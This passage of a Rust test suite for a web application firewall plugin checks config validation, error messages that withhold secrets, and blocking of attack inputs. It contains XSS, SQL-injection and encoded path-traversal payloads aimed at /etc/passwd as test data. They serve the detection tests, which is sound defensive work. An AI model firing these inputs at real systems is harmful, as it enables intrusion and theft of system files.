    folded_ctx
        .headers
        .insert("content-type".into(), "text/plain".into());
    let folded_headers = folded_ctx.headers.clone();
    let folded_result = plugin
        .on_final_request_body_with_context(&mut folded_ctx, &folded_headers, b"evil-literal")
        .await;
    assert!(matches!(folded_result, PluginResult::Reject { .. }));
    assert_eq!(
        folded_ctx.metadata.get("waf.rule_hits").map(String::as_str),
        Some("CUSTOM-REGEX-I")
    );
}

#[test]
fn invalid_custom_regex_is_rejected() {
    let err = Waf::new(&json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-1",
            "name": "bad",
            "category": "custom",
            "severity": "high",
            "target": "query_values",
            "match_kind": "regex",
            "pattern": "("
        }]
    }))
    .unwrap_err();

    assert!(err.contains("invalid or too complex"), "{err}");
}

#[test]
fn luhn_match_kind_requires_body_target() {
    let err = Waf::new(&json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-LUHN-1",
            "name": "bad target",
            "category": "custom",
            "severity": "high",
            "target": "query_values",
            "match_kind": "luhn"
        }]
    }))
    .unwrap_err();

    assert!(err.contains("match_kind luhn is only supported for body targets"));
}

#[test]
fn target_object_rejects_irrelevant_fields() {
    let err = Waf::new(&json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-BAD-NAMES",
            "name": "bad names",
            "category": "custom",
            "severity": "high",
            "target": { "type": "query_values", "names": ["x-forwarded-for"] },
            "match_kind": "contains",
            "pattern": "needle"
        }]
    }))
    .unwrap_err();
    assert!(err.contains("does not support `names`"));

    let err = Waf::new(&json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-BAD-PATH",
            "name": "bad path",
            "category": "custom",
            "severity": "high",
            "target": { "type": "response_body", "path": "message" },
            "match_kind": "contains",
            "pattern": "needle"
        }]
    }))
    .unwrap_err();
    assert!(err.contains("does not support `path`"));
}

#[test]
fn header_value_target_names_must_be_non_empty_when_provided() {
    let err = Waf::new(&json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-EMPTY-NAMES",
            "name": "empty names",
            "category": "custom",
            "severity": "high",
            "target": { "type": "header_values", "names": [] },
            "match_kind": "contains",
            "pattern": "needle"
        }]
    }))
    .unwrap_err();

    assert!(err.contains("names"));
    assert!(err.contains("non-empty"));
}

/// OpenAPI `WafRule.target` must accept exactly the shapes WAF construction accepts
/// (issue #2327): no string `body_json_path`, required non-empty `path` for JSON-path
/// objects, `names` only on header-value targets with `minItems: 1`, and runtime aliases.
#[test]
fn waf_rule_target_openapi_runtime_parity() {
    use serde_json::Value as JsonValue;

    let spec: JsonValue =
        serde_yaml::from_str(include_str!("../../../openapi.yaml")).expect("openapi.yaml parses");
    let target_schema = spec
        .pointer("/components/schemas/WafRule/properties/target")
        .expect("WafRule.target schema");
    let validator = jsonschema::draft202012::options()
        .build(target_schema)
        .expect("WafRule.target schema compiles");

    let waf_with_target = |target: &JsonValue| {
        Waf::new(&json!({
            "mode": "monitor",
            "include_default_rules": false,
            "custom_rules": [{
                "id": "CUSTOM-TARGET-PARITY",
                "name": "parity",
                "category": "custom",
                "severity": "high",
                "target": target,
                "match_kind": "contains",
                "pattern": "needle"
            }]
        }))
    };

    let valid_targets = [
        json!("header_values"),
        json!("request_headers"),
        json!("query_values"),
        json!("request_query"),
        json!("url_path"),
        json!("request_path"),
        json!("full_url"),
        json!("request_url"),
        json!("method"),
        json!("request_method"),
        json!("body_text"),
        json!("request_body"),
        json!("response_body"),
        json!({ "type": "header_values" }),
        json!({ "type": "request_headers", "names": ["x-forwarded-for"] }),
        json!({ "type": "query_values" }),
        json!({ "type": "request_query" }),
        json!({ "type": "body_json_path", "path": "messages.0.content" }),
        json!({ "type": "response_headers" }),
    ];
    for target in &valid_targets {
        assert!(
            validator.validate(target).is_ok(),
            "schema must accept valid target: {target}"
        );
        assert!(
            waf_with_target(target).is_ok(),
            "runtime must accept schema-valid target: {target}"
        );
    }

    let invalid_targets = [
        // Issue reproductions: OpenAPI previously accepted these; runtime rejected.
        json!("body_json_path"),
        json!({ "type": "body_json_path" }),
        json!({ "type": "response_body", "path": "message" }),
        json!({ "type": "query_values", "names": ["x-forwarded-for"] }),
        json!({ "type": "header_values", "names": [] }),
        // Additional shape guards encoded in the schema.
        json!({ "type": "body_json_path", "path": "" }),
        json!({ "type": "header_values", "path": "x" }),
        json!({ "type": "body_json_path", "path": "a.b", "names": ["x"] }),
        // Object-form targets are a fixed-shape enforcement boundary. Runtime
        // admission and OpenAPI must both reject unrelated extension keys.
        json!({ "type": "query_values", "extension": true }),
    ];
    for target in &invalid_targets {
        assert!(
            validator.validate(target).is_err(),
            "schema must reject invalid target: {target}"
        );
        assert!(
            waf_with_target(target).is_err(),
            "runtime must reject schema-invalid target: {target}"
        );
    }
}

#[test]
fn waf_is_security_critical() {
    assert_eq!(
        plugin_failure_policy("waf"),
        Some(PluginFailurePolicy::FailClosed)
    );
}

#[test]
fn unknown_keys_are_rejected_before_defaults_weaken_policy() {
    use ferrum_edge::plugins::validate_plugin_config;

    // Representative typos across every fixed-shape boundary named by
    // GHSA-6jg8-fjwq-gw8j. Construction must fail before defaults can leave
    // built-ins monitor-only or omit stream/exemption guards.
    let cases: &[(&str, serde_json::Value, &str, Option<&str>)] = &[
        (
            "default_rule_actoin",
            json!({
                "mode": "enforce",
                "default_rule_actoin": "enforce"
            }),
            "config.default_rule_actoin",
            Some("default_rule_action"),
        ),
        (
            "custom_rules.actoin",
            json!({
                "include_default_rules": false,
                "custom_rules": [{
                    "id": "CUSTOM-1",
                    "category": "custom",
                    "target": "query_values",
                    "pattern": "x",
                    "actoin": "enforce"
                }]
            }),
            "config.custom_rules[0].actoin",
            Some("action"),
        ),
        (
            "target.namse",
            json!({
                "include_default_rules": false,
                "custom_rules": [{
                    "id": "CUSTOM-2",
                    "category": "custom",
                    "target": { "type": "header_values", "namse": ["x-api-key"] },
                    "pattern": "x"
                }]
            }),
            "config.custom_rules[0].target.namse",
            Some("names"),
        ),
        (
            "conditions.path",
            json!({
                "include_default_rules": false,
                "custom_rules": [{
                    "id": "CUSTOM-3",
                    "category": "custom",
                    "target": "query_values",
                    "pattern": "x",
                    "action": "enforce",
                    "conditions": { "path": ["/admin"] }
                }]
            }),
            "config.custom_rules[0].conditions.path",
            Some("paths"),
        ),
        (
            "global_exemptions.header_presnt",
            json!({
                "global_exemptions": { "header_presnt": { "x-skip-waf": null } }
            }),
            "config.global_exemptions.header_presnt",
            Some("header_present"),
        ),
        (
            "scoring.block_threshhold",
            json!({
                "scoring": { "enabled": true, "block_threshhold": 5 }
            }),
            "config.scoring.block_threshhold",
            Some("block_threshold"),
        ),
        (
            "stream.tcp_require_tsl",
            json!({
                "include_default_rules": false,
                "stream": { "tcp_require_tsl": true }
            }),
            "config.stream.tcp_require_tsl",
            Some("tcp_require_tls"),
        ),
        (
            "stream.signatures.actoin",
            json!({
                "include_default_rules": false,
                "stream": {
                    "signatures": [{
                        "id": "SIG-1",
                        "pattern": "evil",
                        "actoin": "enforce"
                    }]
                }
            }),
            "config.stream.signatures[0].actoin",
            Some("action"),
        ),
        (
            "rule_overrides.severty",
            json!({
                "rule_overrides": { "FE-SQLI-001": { "severty": "critical" } }
            }),
            r#"config.rule_overrides[\"FE-SQLI-001\"].severty"#,
            Some("severity"),
        ),
    ];

    for (label, config, path, suggestion) in cases {
        let err = Waf::new(config)
            .err()
            .unwrap_or_else(|| panic!("{label}: constructor must reject unknown key"));
        assert!(
            err.contains("unknown configuration key"),
            "{label}: expected unknown-key error, got {err}"
        );
        assert!(err.contains(path), "{label}: expected path {path} in {err}");
        if let Some(hint) = suggestion {
            assert!(
                err.contains(hint),
                "{label}: expected suggestion {hint} in {err}"
            );
        }
        let shared = validate_plugin_config("waf", config)
            .err()
            .unwrap_or_else(|| panic!("{label}: shared admission must reject"));
        assert!(
            shared.contains(path),
            "{label}: shared admission path mismatch: {shared}"
        );
    }

    assert_eq!(
        plugin_failure_policy("waf"),
        Some(PluginFailurePolicy::FailClosed)
    );
}

#[test]
fn rendered_unknown_waf_keys_keep_fixed_paths_and_nonzero_ordinals() {
    let rule = |id| {
        json!({
            "id": id,
            "name": "WAF_RULE_NAME",
            "category": "WAF_CATEGORY",
            "target": {"type": "header_values", "names": ["WAF_HEADER_NAME"]},
            "pattern": "WAF_PATTERN",
            "conditions": {}
        })
    };
    let config = json!({
        "mode": "monitor",
        "include_default_rules": false,
        "scoring": {},
        "global_exemptions": {},
        "custom_rules": [rule("WAF_FIRST_RULE"), rule("WAF_SECOND_RULE")],
        "stream": {"signatures": [
            {"id": "WAF_FIRST_SIGNATURE", "pattern": "first"},
            {"id": "WAF_SECOND_SIGNATURE", "pattern": "WAF_PATTERN"}
        ]}
    });
    Waf::new(&config).expect("preceding entries and unmodified config must be valid");

    for (pointer, path, typo, suggestion) in [
        ("", "config", "modde", "mode"),
        (
            "/scoring",
            "config.scoring",
            "block_threshhold",
            "block_threshold",
        ),
        (
            "/global_exemptions",
            "config.global_exemptions",
            "header_presnt",
            "header_present",
        ),
        (
            "/stream",
            "config.stream",
            "tcp_require_tsl",
            "tcp_require_tls",
        ),
        (
            "/stream/signatures/1",
            "config.stream.signatures[1]",
            "patern",
            "pattern",
        ),
        (
            "/custom_rules/1",
            "config.custom_rules[1]",
            "actoin",
            "action",
        ),
        (
            "/custom_rules/1/target",
            "config.custom_rules[1].target",
            "typee",
            "type",
        ),
        (
            "/custom_rules/1/conditions",
            "config.custom_rules[1].conditions",
            "methdos",
            "methods",
        ),
    ] {
        for supplied in [
            "WAF_UNKNOWN_KEY",
            "876543210",
            "config.custom_rules[876543210].target",
            "'WAF_UNKNOWN_KEY\"\\\n`config`",
        ] {
            let mut invalid = config.clone();
            let object = invalid.pointer_mut(pointer).unwrap();
            // Required fields such as pattern/type are absent when the typo
            // is inserted, so the real caller must still reach key rejection.
            object.as_object_mut().unwrap().remove(suggestion);
            add_unknown_waf_keys(object, supplied, typo);
            assert_rendered_waf_unknown_keys(&invalid, path, suggestion, &[supplied, typo]);
        }
    }
}

#[test]
fn rendered_override_keys_never_become_visible_schema_context() {
    for supplied in [
        "WAF_OVERRIDE_ID",
        "876543210",
        "config.custom_rules[876543210].conditions",
        "'WAF_OVERRIDE_ID\"\\\n`config`",
    ] {
        let config = json!({
            "mode": "monitor",
            "include_default_rules": false,
            "custom_rules": [{
                "id": supplied,
                "category": "WAF_CATEGORY",
                "target": "query_values",
                "pattern": "WAF_PATTERN"
            }],
            "rule_overrides": {(supplied): {"conditions": {}}}
        });
        Waf::new(&config).expect("supplied id must name a valid custom rule");
        for (conditions, path, typo, suggestion) in [
            (false, "config.rule_overrides", "severty", "severity"),
            (
                true,
                "config.rule_overrides.conditions",
                "methdos",
                "methods",
            ),
        ] {
            let mut invalid = config.clone();
            let object = &mut invalid["rule_overrides"][supplied];
            let object = if conditions {
                &mut object["conditions"]
            } else {
                object
            };
            add_unknown_waf_keys(object, "'WAF_UNKNOWN_KEY\"\\\n`config`", typo);
            assert_rendered_waf_unknown_keys(&invalid, path, suggestion, &[supplied, typo]);
        }
    }
}

fn add_unknown_waf_keys(object: &mut serde_json::Value, supplied: &str, typo: &str) {
    object[typo] = json!("'WAF_SCALAR_VALUE\"\\\n`config`");
    object[supplied] = json!({"WAF_PAYLOAD_KEY": "WAF_PAYLOAD_VALUE"});
    object["WAF_ARRAY_KEY"] = json!([{"WAF_NESTED_KEY": "WAF_NESTED_VALUE"}, 765432109]);
}

fn assert_rendered_waf_unknown_keys(
    config: &serde_json::Value,
    path: &str,
    suggestion: &str,
    withheld: &[&str],
) {
    let error = Waf::new(config).expect_err("unknown keys must reject construction");
    let rendered = render_startup_error(anyhow::Error::msg(error), &[]);
    assert!(rendered.contains(&format!("waf: `{path}`:")), "{rendered}");
    assert!(
        rendered.contains("unknown configuration key(s)"),
        "{rendered}"
    );
    assert!(
        rendered.contains(&format!("did you mean `{suggestion}`?")),
        "{rendered}"
    );
    for marker in [
        "WAF_UNKNOWN_KEY",
        "WAF_OVERRIDE_ID",
        "WAF_FIRST_RULE",
        "WAF_SECOND_RULE",
        "WAF_RULE_NAME",
        "WAF_CATEGORY",
        "WAF_HEADER_NAME",
        "WAF_PATTERN",
        "WAF_FIRST_SIGNATURE",
        "WAF_SECOND_SIGNATURE",
        "WAF_SCALAR_VALUE",
        "WAF_PAYLOAD_KEY",
        "WAF_PAYLOAD_VALUE",
        "WAF_ARRAY_KEY",
        "WAF_NESTED_KEY",
        "WAF_NESTED_VALUE",
        "876543210",
        "765432109",
    ]
    .into_iter()
    .chain(withheld.iter().copied())
    {
        assert!(!rendered.contains(marker), "{marker} leaked: {rendered}");
    }
}

fn assert_rendered_waf_rejection(config: &serde_json::Value, expected: &str, withheld: &[&str]) {
    let error = Waf::new(config).expect_err("invalid configuration must reject construction");
    let rendered = render_startup_error(anyhow::Error::msg(error), &[]);
    assert!(rendered.contains(expected), "{rendered}");
    for supplied in ["WAF_RESIDUAL_SECRET"]
        .into_iter()
        .chain(withheld.iter().copied())
    {
        assert!(!rendered.contains(supplied), "{supplied}: {rendered}");
    }
    assert!(!rendered.contains('\n'), "{rendered}");
}

fn assert_rendered_waf_entry_rejection(config: &serde_json::Value, path: &str, reason: &str) {
    let error = Waf::new(config).expect_err("invalid entry must reject construction");
    let rendered = render_startup_error(anyhow::Error::msg(error), &[]);
    assert!(rendered.contains(&format!("waf: `{path}`:")), "{rendered}");
    assert!(rendered.contains(reason), "{rendered}");
    for withheld in ["WAF_ENTRY_", "918273641"] {
        assert!(!rendered.contains(withheld), "{rendered}");
    }
    assert!(!rendered.contains('\n'), "{rendered}");
}

#[test]
fn rendered_stream_signature_failures_keep_each_source_ordinal() {
    let first_id = "'WAF_ENTRY_FIRST\"\\`config`";
    let second_id = "'WAF_ENTRY_SECOND\"\\`config`";
    let token = "'WAF_ENTRY_SECRET\"\\\n`password=WAF_ENTRY_PASSWORD`";
    for first_action in [serde_json::Value::Null, json!("disabled")] {
        let config = json!({
            "include_default_rules": false,
            "stream": {"signatures": [
                {"id": first_id, "pattern": "WAF_ENTRY_FIRST_PATTERN", "action": first_action},
                {"id": second_id, "pattern": "WAF_ENTRY_SECOND_PATTERN",
                 "severity": null, "action": null}
            ]}
        });
        Waf::new(&config).expect("default/null fields and a preceding disabled entry stay valid");
        for (field, value, reason) in [
            ("id", None, "requires `id`"),
            ("pattern", None, "requires `pattern`"),
            ("id", Some(json!(first_id)), "duplicate stream signature id"),
            ("severity", Some(json!(token)), "invalid `severity`"),
            (
                "action",
                Some(json!(token)),
                "must be one of enforce, monitor, disabled",
            ),
            (
                "id",
                Some(json!({"WAF_ENTRY_KEY": token})),
                "`id` must be a string",
            ),
            ("id", Some(json!("")), "`id` must be non-empty"),
            (
                "pattern",
                Some(json!([token])),
                "`pattern` must be a string",
            ),
            ("pattern", Some(json!("")), "`pattern` must be non-empty"),
            (
                "severity",
                Some(json!(918273641)),
                "`severity` must be a string",
            ),
            ("action", Some(json!([token])), "`action` must be a string"),
            (
                "pattern",
                Some(json!("[WAF_ENTRY_PATTERN")),
                "is invalid or too complex",
            ),
        ] {
            let mut invalid = config.clone();
            let entry = invalid["stream"]["signatures"][1].as_object_mut().unwrap();
            if let Some(value) = value {
                entry.insert(field.to_string(), value);
            } else {
                entry.remove(field);
            }
            assert_rendered_waf_entry_rejection(&invalid, "config.stream.signatures[1]", reason);
        }
        let mut invalid = config.clone();
        invalid["stream"]["signatures"][1] = json!([token]);
        assert_rendered_waf_entry_rejection(
            &invalid,
            "config.stream.signatures[1]",
            "must be an object",
        );
    }
}

#[test]
fn rendered_custom_rule_parse_failures_keep_each_source_ordinal() {
    let token = "'WAF_ENTRY_SECRET\"\\\n`password=WAF_ENTRY_PASSWORD`";
    let config = json!({
        "include_default_rules": false,
        "custom_rules": [
            {"id": "WAF_ENTRY_FIRST", "category": "WAF_ENTRY_CATEGORY",
             "target": "query_values", "pattern": "WAF_ENTRY_FIRST_PATTERN"},
            {"id": token, "category": "WAF_ENTRY_CATEGORY",
             "target": "query_values", "pattern": "WAF_ENTRY_SECOND_PATTERN"}
        ]
    });
    Waf::new(&config).expect("preceding entries and omitted optional fields stay valid");
    for (field, value, reason) in [
        ("id", None, "missing required string `id`"),
        ("category", None, "missing required string `category`"),
        ("target", None, "requires `target`"),
        ("severity", Some(json!(token)), "severity must be one of"),
        (
            "action",
            Some(json!(token)),
            "must be one of enforce, monitor, disabled",
        ),
        ("match_kind", Some(json!(token)), "match_kind must be regex"),
        ("id", Some(json!([token])), "`id` must be a string"),
        ("name", Some(json!([token])), "`name` must be a string"),
        (
            "category",
            Some(json!(918273641)),
            "`category` must be a string",
        ),
        (
            "severity",
            Some(json!([token])),
            "`severity` must be a string",
        ),
        ("action", Some(json!([token])), "`action` must be a string"),
        (
            "match_kind",
            Some(json!([token])),
            "`match_kind` must be a string",
        ),
        (
            "pattern",
            Some(json!([token])),
            "`pattern` must be a string",
        ),
        (
            "target",
            Some(json!([token])),
            "target must be a string or object",
        ),
        ("target", Some(json!({})), "missing required string `type`"),
        (
            "target",
            Some(json!({"type": "header_values", "names": [918273641]})),
            "`names` entries must be strings",
        ),
        (
            "conditions",
            Some(json!([token])),
            "conditions must be an object",
        ),
        (
            "conditions",
            Some(json!({"paths": [918273641]})),
            "`paths` entries must be strings",
        ),
        (
            "fp_filters",
            Some(json!([918273641])),
            "`fp_filters` entries must be strings",
        ),
        (
            "paranoia_min",
            Some(json!([token])),
            "`paranoia_min` must be an integer",
        ),
        ("score", Some(json!([token])), "`score` must be an integer"),
    ] {
        let mut invalid = config.clone();
        let entry = invalid["custom_rules"][1].as_object_mut().unwrap();
        if let Some(value) = value {
            entry.insert(field.to_string(), value);
        } else {
            entry.remove(field);
        }
        assert_rendered_waf_entry_rejection(&invalid, "config.custom_rules[1]", reason);
    }
    let mut invalid = config.clone();
    invalid["custom_rules"][1] = json!([token]);
    assert_rendered_waf_entry_rejection(
        &invalid,
        "config.custom_rules[1]",
        "entries must be objects",
    );
}

#[test]
fn rendered_custom_rule_compile_failures_keep_source_ordinals_before_filtering() {
    let token = "'WAF_ENTRY_SECRET\"\\\n`password=WAF_ENTRY_PASSWORD`";
    for include_default_rules in [false, true] {
        for preceding in [json!({"action": "disabled"}), json!({"paranoia_min": 4})] {
            let mut config = json!({
                "include_default_rules": include_default_rules,
                "custom_rules": [
                    {"id": token, "category": "WAF_ENTRY_CATEGORY",
                     "target": "query_values", "pattern": "WAF_ENTRY_FIRST_PATTERN"},
                    {"id": "WAF_ENTRY_SECOND", "category": "WAF_ENTRY_CATEGORY",
                     "target": "query_values", "pattern": "WAF_ENTRY_SECOND_PATTERN"}
                ]
            });
            for (key, value) in preceding.as_object().unwrap() {
                config["custom_rules"][0][key] = value.clone();
            }
            Waf::new(&config)
                .expect("built-ins and filtered entries must not shift source ordinals");
            for (overlay, reason) in [
                (json!({"id": token}), "duplicate rule id"),
                (json!({"pattern": null}), "pattern must be non-empty"),
                (
                    json!({"paranoia_min": 5}),
                    "paranoia_min must be from 1 to 4",
                ),
                (
                    json!({"fp_filters": ["[WAF_ENTRY_FILTER"]}),
                    "is invalid or too complex",
                ),
                (
                    json!({"match_kind": "cidr", "pattern": token}),
                    "invalid CIDR",
                ),
                (
                    json!({"conditions": {"paths": ["~[WAF_ENTRY_CONDITION"]}}),
                    "invalid conditions.paths regex",
                ),
                (
                    json!({"target": {"type": "body_json_path", "path": "WAF_ENTRY_PATH..key"}}),
                    "body_json_path contains an empty segment",
                ),
                (
                    json!({"target": {"type": "body_json_path", "path": "WAF_ENTRY_PATH"},
                           "pattern": "[WAF_ENTRY_PATTERN"}),
                    "invalid regex or complexity limit exceeded",
                ),
            ] {
                let mut invalid = config.clone();
                for (key, value) in overlay.as_object().unwrap() {
                    invalid["custom_rules"][1][key] = value.clone();
                }
                assert_rendered_waf_entry_rejection(&invalid, "config.custom_rules[1]", reason);
            }
        }
    }
}

#[test]
fn rendered_waf_fixed_field_rejections_keep_bounds_and_withhold_values() {
    let token = "'WAF_RESIDUAL_SECRET\"`\\\n";
    for (config, expected, supplied) in [
        (
            json!({"paranoia_level": 5}),
            "waf: `paranoia_level` must be from 1 to 4",
            "5",
        ),
        (
            json!({"max_scan_bytes": 0}),
            "waf: `max_scan_bytes` must be greater than zero",
            "0",
        ),
        (
            json!({"default_rule_action": "enforce", "reject_status_code": 600}),
            "waf: `reject_status_code` must be from 400 to 599",
            "600",
        ),
        (
            json!({"on_scan_timeout": token}),
            "waf: `on_scan_timeout` must be allow, block, fail_closed, or log_and_allow; got",
            token,
        ),
        (
            json!({"on_body_too_large": token}),
            "waf: `on_body_too_large` must be fail_closed, scan_truncated, skip, or block; got",
            token,
        ),
        (
            json!({"scoring": token}),
            "waf: `scoring` must be an object",
            token,
        ),
        (
            json!({"scoring": {"block_threshold": 4_294_967_296u64}}),
            "waf: `scoring.block_threshold` is too large",
            "4294967296",
        ),
        (
            json!({"scoring": {"block_threshold": 0}}),
            "waf: `scoring.block_threshold` must be greater than zero",
            "0",
        ),
        (
            json!({"scoring": {"weights": token}}),
            "waf: `scoring.weights` must be an object",
            token,
        ),
        (
            json!({"stream": token}),
            "waf: `stream` must be an object",
            token,
        ),
        (
            json!({"stream": {"signatures": token}}),
            "waf: `stream.signatures` must be an array",
            token,
        ),
    ] {
        assert_rendered_waf_rejection(&config, expected, &[supplied]);
    }
}

#[test]
fn rendered_waf_target_rejections_keep_fixed_fields_and_withhold_supplied_targets() {
    let token = "'WAF_RESIDUAL_SECRET\"`\\\n";
    for (target, expected) in [
        (
            json!({"type": token, "path": token}),
            "does not support `path`; `path` is only valid for body_json_path",
        ),
        (
            json!({"type": token, "names": [token]}),
            "does not support `names`; `names` is only valid for header_values/request_headers",
        ),
        (
            json!({"type": "header_values", "names": []}),
            "waf: header_values target `names` must be non-empty when provided",
        ),
        (
            json!({"type": "body_json_path"}),
            "waf: body_json_path target requires string `path`",
        ),
    ] {
        let config = json!({
            "include_default_rules": false,
            "custom_rules": [{
                "id": token,
                "category": token,
                "target": target,
                "match_kind": "contains",
                "pattern": token
            }]
        });
        assert_rendered_waf_rejection(&config, expected, &[token]);
    }
}

#[test]
fn rendered_waf_enforcement_rejection_keeps_all_fixed_remedies() {
    for config in [
        json!({}),
        json!({"default_rule_action": "enforce", "request_inspection": false}),
    ] {
        let error = Waf::new(&config).expect_err("unreachable enforcement must still reject");
        let rendered = render_startup_error(anyhow::Error::msg(error), &[]);
        for expected in [
            "waf: `mode` is `enforce` but no enabled enforcement path can block traffic",
            "Built-in rules are monitor-only by default",
            "set `default_rule_action` to `enforce`",
            "`rule_modes` / `custom_rules[].action`",
            "enable anomaly scoring over an inspected HTTP rule",
            "enable a stream enforcement rule",
            "set `on_body_too_large` to `block` on an inspected body surface",
            "set `on_unlisted_content_type` to `block` with request-body inspection on",
        ] {
            assert!(rendered.contains(expected), "{rendered}");
        }
        assert!(!rendered.contains("<redacted"), "{rendered}");
    }
}

#[test]
fn intentional_open_maps_and_valid_closed_configs_still_construct() {
    // rule_modes / rule_overrides keys are operator-defined rule ids.
    // conditions.headers and global_exemptions.header_present keys are
    // operator-defined header names. Closing those maps would reject
    // legitimate dynamic keys.
    let plugin = Waf::new(&json!({
        "mode": "enforce",
        "default_rule_action": "enforce",
        "paranoia_level": 1,
        "rule_modes": { "FE-XSS-001": "monitor" },
        "rule_overrides": {
            "FE-SQLI-001": {
                "action": "enforce",
                "conditions": {
                    "paths": ["/api*"],
                    "headers": { "x-tenant": "prod" }
                }
            }
        },
        "scoring": {
            "enabled": true,
            "block_threshold": 7,
            "weights": { "high": 5, "critical": 10 }
        },
        "global_exemptions": {
            "paths": ["/health"],
            "header_present": { "x-skip-waf": "0123456789abcdef-waf-bypass" }
        },
        "custom_rules": [{
            "id": "CUSTOM-OPEN",
            "category": "custom",
            "target": { "type": "header_values", "names": ["x-api-key"] },
            "match_kind": "contains",
            "pattern": "needle",
            "action": "enforce",
            "conditions": {
                "methods": ["POST"],
                "headers": { "content-type": "application/json" },
                "consumers": ["alice"]
            }
        }],
        "stream": {
            "tcp_require_tls": true,
            "inspect_tcp": true,
            "signatures": [{
                "id": "SIG-OK",
                "pattern": "GET /",
                "severity": "high",
                "action": "enforce"
            }]
        }
    }))
    .expect("valid closed + intentional open-map config must construct");
    assert_eq!(plugin.name(), "waf");
}

#[tokio::test]
async fn duplicate_query_key_cannot_smuggle_payload_past_query_values_rule() {
    // Regression: `materialize_query_params()` collapses duplicate keys into a
    // `HashMap`. The proxy materializes query params before WAF authorize runs,
    // so `?q=<script>&q=ok` previously left only `q=ok` visible in the normal
    // pipeline and the XSS payload slipped past an enforced query_values rule.
    // The fix preserves the raw query string after materialization and scans
    // each raw pair.
    let plugin = waf(json!({
        "rule_modes": { "FE-XSS-001": "enforce" }
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=%3Cscript%3Ealert(1)%3C/script%3E&q=ok".into());
    ctx.materialize_query_params();
    assert_eq!(
        ctx.query_params.get("q").map(String::as_str),
        Some("ok"),
        "materialized HashMap should mirror the proxy path and keep the last duplicate"
    );
    assert!(
        ctx.raw_query_string().is_some(),
        "raw query must remain available for WAF duplicate-pair inspection"
    );

    let result = plugin.authorize(&mut ctx).await;

    match result {
        PluginResult::Reject { status_code, .. } => assert_eq!(status_code, 403),
        other => panic!("expected reject, got {other:?}"),
    }
    assert_eq!(
        ctx.metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-XSS-001")
    );
}

#[tokio::test]
async fn parsed_query_params_are_scanned_when_raw_query_is_absent() {
    let plugin = waf(json!({
        "rule_modes": {
            "FE-XSS-001": "enforce",
            "FE-PATHTRAV-001": "enforce"
        }
    }))
    .unwrap();
    let mut query_ctx = ctx("GET", "/search");
    query_ctx
        .query_params
        .insert("q".into(), "<script>alert(1)</script>".into());

    let result = plugin.authorize(&mut query_ctx).await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        query_ctx
            .metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-XSS-001")
    );

    let mut full_url_ctx = ctx("GET", "/download");
    full_url_ctx
        .query_params
        .insert("file".into(), "../etc/passwd".into());
    let result = plugin.authorize(&mut full_url_ctx).await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        full_url_ctx
            .metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-PATHTRAV-001")
    );
}

#[tokio::test]
async fn plus_encoded_query_space_is_detected_by_query_value_rules() {
    let plugin = waf(json!({
        "rule_modes": { "FE-SQLI-001": "enforce" }
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=union+select".into());
    ctx.materialize_query_params();

    let result = plugin.authorize(&mut ctx).await;

    match result {
        PluginResult::Reject { status_code, .. } => assert_eq!(status_code, 403),
        other => panic!("expected reject, got {other:?}"),
    }
    assert_eq!(
        ctx.metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-SQLI-001")
    );
}

fn pathtrav_lfi_enforced_waf() -> Waf {
    waf(json!({
        "mode": "enforce",
        "rule_modes": {
            "FE-PATHTRAV-001": "enforce",
            "FE-PATHTRAV-002": "enforce",
            "FE-LFI-001": "enforce"
        }
    }))
    .unwrap()
}

#[tokio::test]
async fn query_encoded_slash_cannot_bypass_path_traversal_or_lfi() {
    // Built-in FullUrl PATHTRAV/LFI signatures historically scanned the raw
    // query, so `%2e` could still match the encoded-dot rule while `%2f` never
    // became `/`. Their compile-time canonical query-value mirror decodes `%2f`
    // (unlike path canonicalization) without rewriting forwarded bytes.
    let plugin = pathtrav_lfi_enforced_waf();

    struct Case {
        query: &'static str,
        expect_pathtrav: bool,
        expect_lfi: bool,
    }

    let cases = [
        Case {
            query: "file=../../../etc/passwd",
            expect_pathtrav: true,
            expect_lfi: true,
        },
        Case {
            query: "file=/etc/passwd",
            expect_pathtrav: false,
            expect_lfi: true,
        },
        Case {
            query: "file=..%2f..%2f..%2fetc/passwd",
            expect_pathtrav: true,
            expect_lfi: true,
        },
        Case {
            query: "file=..%2F..%2F..%2Fetc/passwd",
            expect_pathtrav: true,
            expect_lfi: true,
        },
        Case {
            query: "file=..%2fetc%2Fpasswd",
            expect_pathtrav: true,
            expect_lfi: true,
        },
        Case {
            query: "file=%2e%2e/%2e%2e/%2e%2e/etc/passwd",
            expect_pathtrav: true,
            expect_lfi: true,
        },
        Case {
            query: "file=%2E%2E%2F%2E%2E%2F%2E%2E%2Fetc%2Fpasswd",
            expect_pathtrav: true,
            expect_lfi: true,
        },
        Case {
            query: "file=%2e%2e%2fetc%2fpasswd",
            expect_pathtrav: true,
            expect_lfi: true,
        },
        Case {
            query: "file=%2e%2E%2fetc%2Fpasswd",
            expect_pathtrav: true,
            expect_lfi: true,
        },
        Case {
            query: "file=%2Fetc%2Fpasswd",
            expect_pathtrav: false,
            expect_lfi: true,
        },
        Case {
            query: "file=%2fetc%2fpasswd",
            expect_pathtrav: false,
            expect_lfi: true,
        },
        Case {
            query: "file=%252e%252e%252fetc%252fpasswd",
            expect_pathtrav: true,
            expect_lfi: true,
        },
        Case {
            query: "file=%252Fetc%252Fpasswd",
            expect_pathtrav: false,
            expect_lfi: true,
        },
        Case {
            query: "file=%252fetc%252fpasswd",
            expect_pathtrav: false,
            expect_lfi: true,
        },
        Case {
            query: "file=%25252Fetc%25252Fpasswd",
            expect_pathtrav: false,
            expect_lfi: true,
        },
    ];

    for case in cases {
        let mut req = ctx("GET", "/w/rec");
        req.set_raw_query_string(case.query.into());

        let result = plugin.authorize(&mut req).await;
        match result {
